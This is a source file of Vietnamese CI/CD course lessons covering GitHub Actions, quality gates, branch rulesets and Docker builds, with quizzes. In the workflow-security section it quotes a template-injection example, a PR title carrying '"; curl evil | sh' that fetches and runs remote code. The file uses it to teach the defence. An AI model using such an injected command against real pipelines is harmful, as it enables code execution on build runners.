import { CodeBlock, DataTable, PipelineFlow, PitfallCallout, SectionHeading, TipCallout } from "@/components/content-blocks";
import type { Lesson } from "@/lib/types";

const intro: Lesson = {
  slug: "what-is-ci-cd-devops",
  title: "CI/CD & DevOps là gì?",
  summary: "Ba khái niệm CI, Continuous Delivery, Continuous Deployment và vì sao chúng là xương sống của DevOps.",
  minutes: 10,
  goals: [
    "Phân biệt Continuous Integration, Continuous Delivery và Continuous Deployment",
    "Hiểu pipeline là gì và mỗi giai đoạn trả lời câu hỏi nào",
    "Nắm tư duy trunk-based: nhánh main luôn ở trạng thái phát hành được",
  ],
  body: (
    <>
      <SectionHeading id="the-problem">Vấn đề CI/CD giải quyết</SectionHeading>
      <p>
        Không có CI/CD, việc phát hành thường là: ai đó build trên máy cá nhân, copy file lên server, chạy vài lệnh tay và
        cầu nguyện. Mỗi lần làm một kiểu, không ai biết chính xác thứ đang chạy ở production được build từ commit nào,
        và lỗi “máy tôi chạy được mà” xảy ra liên tục.
      </p>
      <p>
        CI/CD biến toàn bộ quá trình đó thành <strong>một chuỗi bước tự động, lặp lại được, có kiểm tra ở mỗi bước</strong>
        — gọi là <em>pipeline</em>. Mỗi thay đổi code đi qua cùng một con đường, nên kết quả luôn dự đoán được.
      </p>

      <SectionHeading id="three-concepts">Ba khái niệm hay bị nhầm</SectionHeading>
      <DataTable
        head={["Khái niệm", "Nghĩa", "Kết thúc ở đâu"]}
        rows={[
          [
            <strong key="a">Continuous Integration (CI)</strong>,
            "Mọi thay đổi được merge thường xuyên vào nhánh chính, và mỗi lần merge/PR đều được build + test tự động.",
            "Một artifact đã qua kiểm tra (ví dụ Docker image)",
          ],
          [
            <strong key="b">Continuous Delivery</strong>,
            "Mọi build qua CI đều có thể phát hành bất cứ lúc nào. Việc đưa lên production cần một người bấm duyệt.",
            "Staging tự động, production chờ phê duyệt",
          ],
          [
            <strong key="c">Continuous Deployment</strong>,
            "Giống Delivery nhưng không có bước duyệt tay: qua hết kiểm tra là lên production luôn.",
            "Production tự động",
          ],
        ]}
      />
      <p>
        Cả hai repo nguồn đều chọn <strong>Continuous Delivery</strong>: staging được deploy tự động, còn production cần
        con người phê duyệt — repo <em>CI-CD-Beginner</em> dùng <em>approval gate</em> của GitHub Environment, repo{" "}
        <em>Kubernetes-GitOps</em> dùng một <em>Pull Request promote</em> (merge PR chính là phê duyệt).
      </p>

      <SectionHeading id="pipeline">Hình dạng một pipeline</SectionHeading>
      <PipelineFlow
        label="Các giai đoạn của pipeline"
        steps={[
          { name: "Commit / PR", note: "dev đẩy code" },
          { name: "Quality gate", note: "lint · type · test" },
          { name: "Security scan", note: "SAST · SCA · secret" },
          { name: "Build", note: "Docker image" },
          { name: "Sign & attest", note: "chữ ký · SBOM" },
          { name: "Staging", note: "tự động" },
          { name: "Production", note: "có phê duyệt" },
        ]}
      />
      <p>Mỗi giai đoạn là một <em>cổng</em> (gate) trả lời một câu hỏi. Fail ở đâu thì dừng ở đó:</p>
      <ul>
        <li><strong>Quality gate</strong>: code có đúng chuẩn, có pass test không?</li>
        <li><strong>Security scan</strong>: có lỗ hổng đã biết, có lộ secret không?</li>
        <li><strong>Build</strong>: có đóng gói được thành artifact chạy được không?</li>
        <li><strong>Sign & attest</strong>: có chứng minh được artifact này đến từ đâu không?</li>
        <li><strong>Deploy</strong>: chạy thật có ổn không (smoke test, canary, metric)?</li>
      </ul>

      <SectionHeading id="devops">DevOps nằm ở đâu?</SectionHeading>
      <p>
        DevOps không phải một công cụ hay một chức danh, mà là cách làm việc trong đó <strong>người viết code cũng chịu
        trách nhiệm đưa code đến người dùng và giữ nó chạy ổn</strong>. CI/CD là phần “tự động hoá” của DevOps; phần còn
        lại là hạ tầng dưới dạng code (IaC), quan sát hệ thống (observability), bảo mật xuyên suốt (DevSecOps) và văn hoá
        rút kinh nghiệm sau sự cố.
      </p>
      <p>Lộ trình của trang này đi theo đúng thứ tự trưởng thành đó:</p>
      <ol>
        <li>CI cơ bản với GitHub Actions và Docker (repo <em>CI-CD-Beginner</em>).</li>
        <li>Bảo mật chuỗi cung ứng: scan, ký, SBOM, provenance.</li>
        <li>Phát hành có kiểm soát: versioning, build một lần, promote theo digest.</li>
        <li>Kubernetes + GitOps + canary + SLO (repo <em>CI-CD-Kubernetes-GitOps</em>).</li>
      </ol>

      <SectionHeading id="trunk-based">Trunk-based development</SectionHeading>
      <p>
        Cả hai repo đều làm việc theo kiểu <em>trunk-based</em>: nhánh tính năng ngắn, merge vào <code>main</code> qua PR,
        và <strong><code>main</code> luôn ở trạng thái phát hành được</strong>. Mỗi commit vào <code>main</code> sinh ra
        một ứng viên release. Muốn vậy thì <code>main</code> phải được bảo vệ: không push thẳng, PR phải xanh CI.
      </p>
      <TipCallout>
        CI/CD không làm code của bạn tốt hơn. Nó làm cho việc <em>biết</em> code có tốt hay không trở nên nhanh, rẻ và
        không phụ thuộc vào trí nhớ của ai cả.
      </TipCallout>
    </>
  ),
  quiz: [
    {
      q: "Pipeline deploy staging tự động, production cần một người bấm duyệt. Đây là gì?",
      options: ["Continuous Integration", "Continuous Delivery", "Continuous Deployment"],
      answer: 1,
      explain: "Delivery = luôn sẵn sàng phát hành, nhưng bước lên production vẫn có người quyết định.",
    },
    {
      q: "Trong trunk-based development, nhánh main nên ở trạng thái nào?",
      options: ["Có thể hỏng tạm thời, sửa sau", "Luôn phát hành được", "Chỉ cập nhật mỗi sprint"],
      answer: 1,
      explain: "Mỗi commit vào main là một ứng viên release, nên main phải luôn xanh.",
    },
  ],
};

const actions: Lesson = {
  slug: "github-actions",
  title: "GitHub Actions từ A đến Z",
  summary: "Cấu trúc workflow: trigger, job, step, needs, matrix, concurrency, permissions, reusable workflow và environment.",
  minutes: 18,
  goals: [
    "Đọc hiểu một file workflow YAML",
    "Dùng needs, matrix, concurrency, outputs đúng cách",
    "Áp dụng nguyên tắc quyền tối thiểu với permissions",
    "Tách logic dùng chung thành reusable workflow",
  ],
  body: (
    <>
      <SectionHeading id="workflow-anatomy">Giải phẫu một workflow</SectionHeading>
      <p>
        Workflow là file YAML trong <code>.github/workflows/</code>. Nó gồm: <strong>khi nào chạy</strong> (
        <code>on</code>), <strong>chạy những job nào</strong> (<code>jobs</code>), mỗi job chạy trên một máy ảo (
        <code>runs-on</code>) và gồm nhiều <strong>step</strong>. Step hoặc là lệnh shell (<code>run</code>), hoặc gọi
        một action có sẵn (<code>uses</code>).
      </p>
      <CodeBlock title=".github/workflows/ci.yml (rút gọn)">{`
name: CI

on:
  pull_request:            # mọi PR
  push:
    branches-ignore: [main] # push lên nhánh khác main

concurrency:
  group: \${{ github.workflow }}-\${{ github.ref }}
  cancel-in-progress: true  # push mới huỷ lần chạy cũ của cùng nhánh

permissions:
  contents: read            # mặc định chỉ đọc

jobs:
  quality:
    runs-on: ubuntu-latest
    timeout-minutes: 15
    steps:
      - uses: actions/checkout@<sha> # v4
        with:
          persist-credentials: false
      - uses: actions/setup-node@<sha> # v4
        with:
          node-version: 22
          cache: npm
      - run: npm ci
      - run: npm run lint
      - run: npm test
`}</CodeBlock>

      <SectionHeading id="trigger">Trigger (on)</SectionHeading>
      <DataTable
        head={["Trigger", "Dùng khi"]}
        rows={[
          [<code key="1">pull_request</code>, "Kiểm tra code trước khi merge (CI)"],
          [<code key="2">push: branches: [main]</code>, "Sau khi merge: build, publish, deploy (CD)"],
          [<code key="3">push: tags: [&apos;v*&apos;]</code>, "Release theo tag semver"],
          [<code key="4">workflow_dispatch</code>, "Chạy tay từ tab Actions (ví dụ workflow promote)"],
          [<code key="5">workflow_call</code>, "Biến workflow thành reusable, được workflow khác gọi"],
          [<code key="6">schedule</code>, "Chạy định kỳ (cron), ví dụ OpenSSF Scorecard"],
        ]}
      />
      <p>
        <code>paths-ignore</code> giúp bỏ qua những thay đổi không cần build. Repo GitOps bỏ qua{" "}
        <code>deploy/envs/*/image.yaml</code> để commit của bot (ghi digest mới) <strong>không kích hoạt build lặp vô
        hạn</strong>.
      </p>

      <SectionHeading id="needs">Thứ tự job: needs và điều kiện</SectionHeading>
      <p>
        Mặc định các job chạy <strong>song song</strong>. <code>needs</code> tạo phụ thuộc: job chỉ chạy khi các job nó
        cần đã thành công. Đây là cách tạo cấu trúc “các cổng kiểm tra chạy song song, chỉ <code>publish</code> chờ tất
        cả”.
      </p>
      <CodeBlock title="publish chờ mọi cổng kiểm tra">{`
publish:
  needs: [app, codeql, security, deploy-lint, e2e]
  if: github.event_name == 'push' && github.ref == 'refs/heads/main'
`}</CodeBlock>
      <PitfallCallout title="Cạm bẫy: job bị skip kéo theo job phía sau">
        <p>
          Nếu một job trong <code>needs</code> bị <em>skip</em> (do <code>if</code> sai), mọi job phụ thuộc cũng bị skip
          theo. Repo CI-CD-Beginner viết rõ điều kiện để xử lý trường hợp <code>release-please</code> bị skip khi chạy từ
          tag:
        </p>
        <CodeBlock>{`
if: >-
  \${{ !cancelled()
      && needs.quality.result == 'success'
      && (needs.release-please.result == 'success' || needs.release-please.result == 'skipped') }}
`}</CodeBlock>
      </PitfallCallout>

      <SectionHeading id="matrix">Matrix: test nhiều phiên bản cùng lúc</SectionHeading>
      <CodeBlock>{`
strategy:
  fail-fast: false        # một bản fail không huỷ các bản còn lại
  matrix:
    node: ["22", "24"]
steps:
  - uses: actions/setup-node@<sha>
    with:
      node-version: \${{ matrix.node }}
`}</CodeBlock>
      <p>Matrix sinh ra hai job <em>Node 22</em> và <em>Node 24</em>. Tên này chính là tên status check bạn sẽ bắt buộc trong branch protection.</p>

      <SectionHeading id="outputs">Truyền dữ liệu giữa các step và job</SectionHeading>
      <p>
        Step ghi vào file <code>$GITHUB_OUTPUT</code>; job khai báo <code>outputs</code>; job khác đọc qua{" "}
        <code>needs.&lt;job&gt;.outputs.&lt;tên&gt;</code>. Đây là cách digest của image đi từ job build tới job deploy.
      </p>
      <CodeBlock>{`
jobs:
  publish:
    outputs:
      digest: \${{ steps.push.outputs.digest }}
    steps:
      - id: push
        run: echo "digest=$(cat digest.txt)" >> "$GITHUB_OUTPUT"

  deploy-staging:
    needs: publish
    steps:
      - env:
          DIGEST: \${{ needs.publish.outputs.digest }}
        run: echo "Deploying $DIGEST"
`}</CodeBlock>

      <SectionHeading id="permissions">Permissions: quyền tối thiểu</SectionHeading>
      <p>
        Mỗi job nhận một <code>GITHUB_TOKEN</code> tạm thời. Repo GitOps đặt <code>permissions: {"{}"}</code> ở cấp
        workflow (không có quyền gì), rồi từng job xin <strong>đúng</strong> quyền nó cần:
      </p>
      <DataTable
        head={["Quyền", "Ai cần", "Để làm gì"]}
        rows={[
          [<code key="1">contents: read</code>, "Gần như mọi job", "checkout code"],
          [<code key="2">packages: write</code>, "publish", "push image lên GHCR"],
          [<code key="3">id-token: write</code>, "publish", "xin OIDC token để ký keyless"],
          [<code key="4">attestations: write</code>, "publish", "ghi SLSA provenance / SBOM"],
          [<code key="5">security-events: write</code>, "codeql, trivy", "đẩy kết quả SARIF lên tab Security"],
          [<code key="6">contents: write</code>, "deploy-staging, release", "commit/tag vào repo"],
        ]}
      />

      <SectionHeading id="concurrency">Concurrency</SectionHeading>
      <p>
        Với CI trên PR, nên <code>cancel-in-progress: true</code> (push mới thì lần chạy cũ vô nghĩa). Với deploy thì{" "}
        <strong>ngược lại</strong>: <code>cancel-in-progress: false</code>, vì huỷ giữa chừng một lần deploy có thể để
        lại hệ thống ở trạng thái nửa vời. Repo GitOps dùng một biểu thức để có cả hai:
      </p>
      <CodeBlock>{`
concurrency:
  group: ci-\${{ github.ref }}
  cancel-in-progress: \${{ github.event_name == 'pull_request' }}
`}</CodeBlock>

      <SectionHeading id="reusable">Reusable workflow</SectionHeading>
      <p>
        Logic dùng chung (quality gate, build Docker) được tách thành workflow có trigger <code>workflow_call</code>.
        CI và CD cùng gọi một file, nên hai nơi không bao giờ lệch nhau. Repo khác cũng gọi được từ xa.
      </p>
      <CodeBlock title="reusable-node-ci.yml">{`
on:
  workflow_call:
    inputs:
      node-versions:
        type: string
        default: '["22", "24"]'
jobs:
  quality:
    strategy:
      matrix:
        node: \${{ fromJSON(inputs.node-versions) }}
`}</CodeBlock>
      <CodeBlock title="ci.yml / cd.yml gọi nó">{`
jobs:
  quality:
    uses: ./.github/workflows/reusable-node-ci.yml
  # hoặc từ repo khác:
  # uses: <owner>/<repo>/.github/workflows/reusable-node-ci.yml@main
`}</CodeBlock>

      <SectionHeading id="environments">Environments và approval gate</SectionHeading>
      <p>
        <code>environment: production</code> gắn job với một GitHub Environment. Trong Settings → Environments bạn bật{" "}
        <strong>Required reviewers</strong>: job sẽ dừng lại chờ người duyệt trước khi chạy. Secret riêng cho từng môi
        trường (ví dụ <code>KUBE_CONFIG</code>) cũng gắn vào environment, nên job staging không đọc được secret
        production.
      </p>

      <SectionHeading id="workflow-security">Bảo mật chính workflow</SectionHeading>
      <ul>
        <li>
          <strong>Pin action theo commit SHA</strong>, không theo tag: <code>uses: actions/checkout@34e1148… # v4.3.1</code>.
          Tag có thể bị đẩy đè nếu tài khoản tác giả action bị chiếm.
        </li>
        <li>
          <code>persist-credentials: false</code> khi checkout, để token không nằm lại trong <code>.git/config</code>.
        </li>
        <li>
          <strong>Không nội suy <code>{"${{ }}"}</code> trực tiếp vào <code>run:</code></strong> — đó là lỗ hổng
          template injection (ví dụ tiêu đề PR chứa <code>&quot;; curl evil | sh</code>). Luôn đi qua <code>env:</code>.
        </li>
        <li>
          Đặt <code>timeout-minutes</code> cho mọi job để job treo không ăn hết phút chạy.
        </li>
        <li>
          Dùng <strong>zizmor</strong> để lint chính các workflow: nó bắt template injection, quyền quá rộng, action
          chưa pin.
        </li>
      </ul>
      <CodeBlock title="Sai và đúng">{`
# SAI: giá trị do người dùng kiểm soát bị chèn thẳng vào shell
- run: echo "\${{ github.event.pull_request.title }}"

# ĐÚNG: đi qua biến môi trường, shell coi nó là dữ liệu
- env:
    TITLE: \${{ github.event.pull_request.title }}
  run: echo "$TITLE"
`}</CodeBlock>
    </>
  ),
  quiz: [
    {
      q: "Vì sao không nên viết ${{ github.event.pull_request.title }} trực tiếp trong run:?",
      options: ["Chạy chậm hơn", "Có thể bị template injection", "GitHub không hỗ trợ"],
      answer: 1,
      explain: "Giá trị được chèn vào script trước khi shell chạy, nên kẻ tấn công điều khiển được lệnh. Hãy truyền qua env.",
    },
    {
      q: "Workflow deploy nên đặt cancel-in-progress thế nào?",
      options: ["true", "false"],
      answer: 1,
      explain: "Huỷ giữa chừng một lần deploy có thể để hệ thống ở trạng thái dở dang.",
    },
    {
      q: "Quyền nào cần để ký image keyless bằng Sigstore?",
      options: ["contents: write", "id-token: write", "actions: write"],
      answer: 1,
      explain: "id-token: write cho phép job xin OIDC token từ GitHub — chính token này là danh tính ký.",
    },
  ],
};

const quality: Lesson = {
  slug: "quality-gate",
  title: "Quality gate: lint, type, test, coverage",
  summary: "Cổng chất lượng đầu tiên của mọi pipeline và cách bắt buộc nó bằng branch protection.",
  minutes: 12,
  goals: [
    "Biết quality gate gồm những bước nào và thứ tự hợp lý",
    "Đặt ngưỡng coverage và báo cáo lên PR",
    "Chuẩn hoá commit/PR title bằng Conventional Commits",
    "Bắt buộc CI xanh trước khi merge bằng Ruleset",
  ],
  body: (
    <>
      <SectionHeading id="components">Thành phần</SectionHeading>
      <DataTable
        head={["Bước", "Công cụ (Node)", "Công cụ (Java)", "Bắt lỗi gì"]}
        rows={[
          ["Cài dependency chuẩn", <code key="1">npm ci</code>, <code key="1j">./mvnw</code>, "Dùng đúng lockfile, không tự nâng version"],
          ["Lint", "ESLint", "—", "Code smell, bug phổ biến"],
          ["Format", <code key="2">prettier --check</code>, "—", "Diff rác do khác format"],
          ["Type check", <code key="3">tsc --noEmit</code>, "javac", "Sai kiểu dữ liệu"],
          ["Unit test + coverage", "Vitest (≥ 80%)", "JUnit + JaCoCo (≥ 80%)", "Logic sai, code không được test"],
        ]}
      />
      <p>
        Workflow chỉ gọi <strong>npm script</strong>, không gọi trực tiếp công cụ. Nhờ vậy dev chạy local đúng y như CI:
      </p>
      <CodeBlock title="package.json">{`
"scripts": {
  "build": "tsc -p tsconfig.build.json",
  "lint": "eslint .",
  "format:check": "prettier --check .",
  "typecheck": "tsc --noEmit",
  "test": "vitest run --coverage"
}
`}</CodeBlock>
      <CodeBlock title="Chạy quality gate ở máy bạn">{`
npm ci
npm run lint && npm run typecheck && npm test
`}</CodeBlock>
      <TipCallout title="npm ci, không phải npm install">
        <code>npm ci</code> cài đúng theo <code>package-lock.json</code> và fail nếu lockfile lệch với{" "}
        <code>package.json</code>. <code>npm install</code> có thể âm thầm nâng version — CI không còn tái lập được.
      </TipCallout>

      <SectionHeading id="coverage">Coverage gate</SectionHeading>
      <p>
        Đặt ngưỡng trong config test (ví dụ 80%) để test fail khi coverage tụt. Repo Beginner còn upload thư mục{" "}
        <code>coverage/</code> làm artifact và comment bảng coverage lên PR (chỉ chạy một lần, ở bản Node 22, để không
        spam). Repo GitOps ghi tỉ lệ coverage vào <code>$GITHUB_STEP_SUMMARY</code> — hiện ngay trên trang tóm tắt của
        lần chạy.
      </p>

      <SectionHeading id="conventional-commits">Conventional Commits và lint PR title</SectionHeading>
      <p>Tiêu đề PR (và commit sau khi squash) phải theo dạng <code>type: mô tả</code>:</p>
      <CodeBlock>{`
feat: thêm endpoint /api/v1/greetings   -> minor (1.2.0 -> 1.3.0)
fix: sửa lỗi timeout khi gọi DB          -> patch (1.2.0 -> 1.2.1)
feat!: đổi format response               -> major (1.2.0 -> 2.0.0)
docs | ci | chore | test | refactor ...  -> không phát hành
`}</CodeBlock>
      <p>
        Action <code>amannn/action-semantic-pull-request</code> chặn PR có tiêu đề sai chuẩn. Đây là điều kiện để{" "}
        <a href="../release-automation-versioning/">release tự động</a> hoạt động.
      </p>

      <SectionHeading id="ruleset">Bắt buộc bằng Ruleset</SectionHeading>
      <p>
        CI xanh chẳng có ý nghĩa nếu vẫn merge được khi CI đỏ. Ruleset của GitHub (Settings → Rules) bảo vệ{" "}
        <code>main</code>:
      </p>
      <CodeBlock title=".github/rulesets/main-branch-protection.json (rút gọn)">{`
{
  "target": "branch",
  "conditions": { "ref_name": { "include": ["~DEFAULT_BRANCH"] } },
  "rules": [
    { "type": "deletion" },
    { "type": "non_fast_forward" },          // cấm force-push
    { "type": "required_linear_history" },
    { "type": "pull_request",
      "parameters": { "required_approving_review_count": 0 } },
    { "type": "required_status_checks",
      "parameters": { "required_status_checks": [
        { "context": "Quality gate / Node 22" },
        { "context": "Quality gate / Node 24" },
        { "context": "CodeQL" },
        { "context": "Lint PR title" }
      ] } }
  ]
}
`}</CodeBlock>
      <PitfallCallout>
        Tên trong <code>required_status_checks</code> phải khớp <strong>chính xác</strong> tên check hiển thị ở tab
        Checks. Sai một ký tự là PR bị kẹt mãi ở trạng thái “Expected — waiting for status”. Làm việc một mình thì để{" "}
        <code>required_approving_review_count: 0</code>; có team thì tăng lên 1 và bật{" "}
        <code>require_code_owner_review</code>.
      </PitfallCallout>
      <p>
        <strong>CODEOWNERS</strong> (<code>.github/CODEOWNERS</code>) chỉ định ai phải review thư mục nào — ví dụ mọi
        thay đổi trong <code>.github/</code> hay <code>deploy/envs/production/</code> phải qua người phụ trách nền tảng.
      </p>
    </>
  ),
  quiz: [
    {
      q: "Vì sao CI nên dùng npm ci thay cho npm install?",
      options: ["Nhanh hơn một chút", "Cài đúng lockfile, fail nếu lệch", "Tự nâng dependency lên bản mới"],
      answer: 1,
      explain: "Build phải tái lập được: cùng commit thì cùng dependency.",
    },
    {
      q: "PR tên “feat!: đổi format API” sẽ làm version nhảy thế nào?",
      options: ["patch", "minor", "major"],
      answer: 2,
      explain: "Dấu ! (hoặc BREAKING CHANGE trong body) đánh dấu thay đổi phá vỡ tương thích → major.",
    },
  ],
};

const docker: Lesson = {
  slug: "docker-for-ci-cd",
  title: "Docker cho CI/CD",
  summary: "Dockerfile production: multi-stage, non-root, distroless, pin digest, healthcheck, multi-arch và smoke test.",
  minutes: 15,
  goals: [
    "Viết Dockerfile multi-stage gọn và an toàn",
    "Hiểu vì sao pin base image theo digest",
    "Build multi-arch bằng buildx và smoke test image trước khi ký",
  ],
  body: (
    <>
      <SectionHeading id="multi-stage">Multi-stage build</SectionHeading>
      <p>
        Mỗi stage làm một việc; image cuối chỉ chứa thứ cần để <em>chạy</em>, không có compiler, devDependencies hay
        source TypeScript.
      </p>
      <CodeBlock title="Dockerfile (Node.js)">{`
# syntax=docker/dockerfile:1
FROM node:22-alpine@sha256:16e2… AS deps
WORKDIR /app
COPY package.json package-lock.json ./
RUN npm ci

FROM node:22-alpine@sha256:16e2… AS build
WORKDIR /app
COPY --from=deps /app/node_modules ./node_modules
COPY . .
RUN npm run build

FROM node:22-alpine@sha256:16e2… AS prod-deps
WORKDIR /app
COPY package.json package-lock.json ./
RUN npm ci --omit=dev

FROM node:22-alpine@sha256:16e2… AS runtime
ENV NODE_ENV=production
WORKDIR /app
COPY --from=prod-deps --chown=node:node /app/node_modules ./node_modules
COPY --from=build --chown=node:node /app/dist ./dist
USER node                       # không chạy bằng root
EXPOSE 3000
HEALTHCHECK --interval=30s --timeout=3s \\
  CMD node -e "fetch('http://localhost:3000/health').then(r=>process.exit(r.ok?0:1)).catch(()=>process.exit(1))"
CMD ["node", "dist/server.js"]
`}</CodeBlock>
      <ul>
        <li>
          <strong>Copy lockfile trước, source sau</strong>: layer <code>npm ci</code> được cache cho tới khi dependency
          đổi.
        </li>
        <li>
          <strong><code>USER node</code></strong>: container bị chiếm quyền cũng không có root.
        </li>
        <li>
          <strong>HEALTHCHECK</strong> dùng chính <code>node</code> (alpine không chắc có curl).
        </li>
        <li>
          <code>.dockerignore</code> loại <code>node_modules</code>, <code>.git</code>, <code>coverage</code> khỏi build
          context.
        </li>
      </ul>

      <SectionHeading id="pin-digest">Pin base image theo digest</SectionHeading>
      <p>
        Tag như <code>node:22-alpine</code> là <em>con trỏ di động</em>: hôm nay và tuần sau có thể là hai image khác
        nhau. Pipeline ký và chứng thực image đầu ra thì đầu vào cũng phải cố định. Viết{" "}
        <strong>cả tag lẫn digest</strong> (<code>node:22-alpine@sha256:…</code>): digest để cố định, tag để
        Dependabot/Renovate biết theo dõi dòng nào và mở PR nâng digest hàng tuần.
      </p>

      <SectionHeading id="distroless">Distroless và layered jar (Java)</SectionHeading>
      <p>Repo GitOps dùng Spring Boot với image runtime <strong>distroless</strong>: không shell, không package manager, chạy uid 65532.</p>
      <CodeBlock title="app/Dockerfile (rút gọn)">{`
FROM eclipse-temurin:21-jdk-noble@sha256:… AS build
WORKDIR /workspace
COPY .mvn .mvn
COPY mvnw pom.xml ./
RUN --mount=type=cache,target=/root/.m2 ./mvnw -B -q dependency:go-offline
COPY src src
# Test đã chạy ở job CI riêng; ở đây chỉ đóng gói
RUN --mount=type=cache,target=/root/.m2 ./mvnw -B -q package -DskipTests \\
 && java -Djarmode=tools -jar target/app.jar extract --layers --launcher --destination extracted

FROM gcr.io/distroless/java21-debian12:nonroot@sha256:…
WORKDIR /app
# Thứ tự từ ít đổi tới hay đổi: lần pull sau chỉ tải layer application
COPY --from=build /workspace/extracted/dependencies/ ./
COPY --from=build /workspace/extracted/spring-boot-loader/ ./
COPY --from=build /workspace/extracted/snapshot-dependencies/ ./
COPY --from=build /workspace/extracted/application/ ./
USER 65532:65532
ENTRYPOINT ["java", "-XX:MaxRAMPercentage=75", "-XX:+ExitOnOutOfMemoryError", \\
  "org.springframework.boot.loader.launch.JarLauncher"]
`}</CodeBlock>
      <TipCallout>
        <code>-XX:MaxRAMPercentage=75</code> cho JVM dùng 75% memory limit của container làm heap — không cần tự tính
        <code>-Xmx</code> cho từng môi trường.
      </TipCallout>

      <SectionHeading id="buildx">Build trong CI với buildx</SectionHeading>
      <CodeBlock title="build multi-arch + SBOM + provenance">{`
- uses: docker/setup-qemu-action@<sha>
- uses: docker/setup-buildx-action@<sha>
- uses: docker/metadata-action@<sha>
  id: meta
  with:
    images: ghcr.io/\${{ github.repository }}
    tags: |
      type=sha
      type=ref,event=branch
      type=raw,value=latest,enable={{is_default_branch}}
- uses: docker/build-push-action@<sha>
  id: build
  env:
    SOURCE_DATE_EPOCH: \${{ steps.epoch.outputs.value }} # = thời điểm commit
  with:
    platforms: linux/amd64,linux/arm64
    tags: \${{ steps.meta.outputs.tags }}
    cache-from: type=gha
    cache-to: type=gha,mode=max
    sbom: true
    provenance: mode=max
    outputs: type=image,push=true,rewrite-timestamp=true
`}</CodeBlock>
      <ul>
        <li><strong>GHCR</strong> (<code>ghcr.io</code>) đăng nhập bằng <code>GITHUB_TOKEN</code>, không cần secret riêng.</li>
        <li><code>cache-from/to: type=gha</code> tái dùng layer giữa các lần chạy.</li>
        <li><code>SOURCE_DATE_EPOCH</code> + <code>rewrite-timestamp</code> giúp layer giống hệt nhau giữa các lần build (reproducible).</li>
      </ul>

      <SectionHeading id="smoke-test">Smoke test trước khi ký</SectionHeading>
      <p>
        Image được chạy thật và gọi <code>/health</code> trên <strong>từng kiến trúc</strong> đã publish. Image không
        khởi động được thì job fail <em>trước bước ký</em>, nên cổng deploy (chỉ nhận image có chữ ký) tự động từ chối
        nó — không cần thêm logic nào.
      </p>
      <CodeBlock>{`
for platform in linux/amd64 linux/arm64; do
  docker image rm -f "$IMAGE" >/dev/null 2>&1 || true
  docker run -d --name smoke --platform "$platform" -p 3000:3000 "$IMAGE"
  for _ in $(seq 60); do curl -fsS localhost:3000/health && break; sleep 1; done
  curl -fsS localhost:3000/health | grep -q '"status":"ok"' || { docker logs smoke; exit 1; }
  docker rm -f smoke
done
`}</CodeBlock>
      <PitfallCallout>
        Đừng “chữa” một smoke test chập chờn bằng <code>continue-on-error: true</code>. Một bài test không thể fail chính
        là lỗi mà nó được viết ra để ngăn.
      </PitfallCallout>
    </>
  ),
  quiz: [
    {
      q: "Vì sao ghi cả tag lẫn digest: node:22-alpine@sha256:…?",
      options: [
        "Docker bắt buộc như vậy",
        "Digest để cố định, tag để bot cập nhật biết theo dòng nào",
        "Để build nhanh hơn",
      ],
      answer: 1,
      explain: "Digest khoá chính xác image; tag giúp Dependabot/Renovate mở PR nâng digest đúng dòng phiên bản.",
    },
    {
      q: "Smoke test đặt trước hay sau bước ký image?",
      options: ["Trước", "Sau"],
      answer: 0,
      explain: "Image hỏng sẽ không bao giờ có chữ ký, nên cổng deploy tự từ chối nó.",
    },
  ],
};

export const foundations = { title: "Phần 1 · Nền tảng CI", lessons: [intro, actions, quality, docker] };
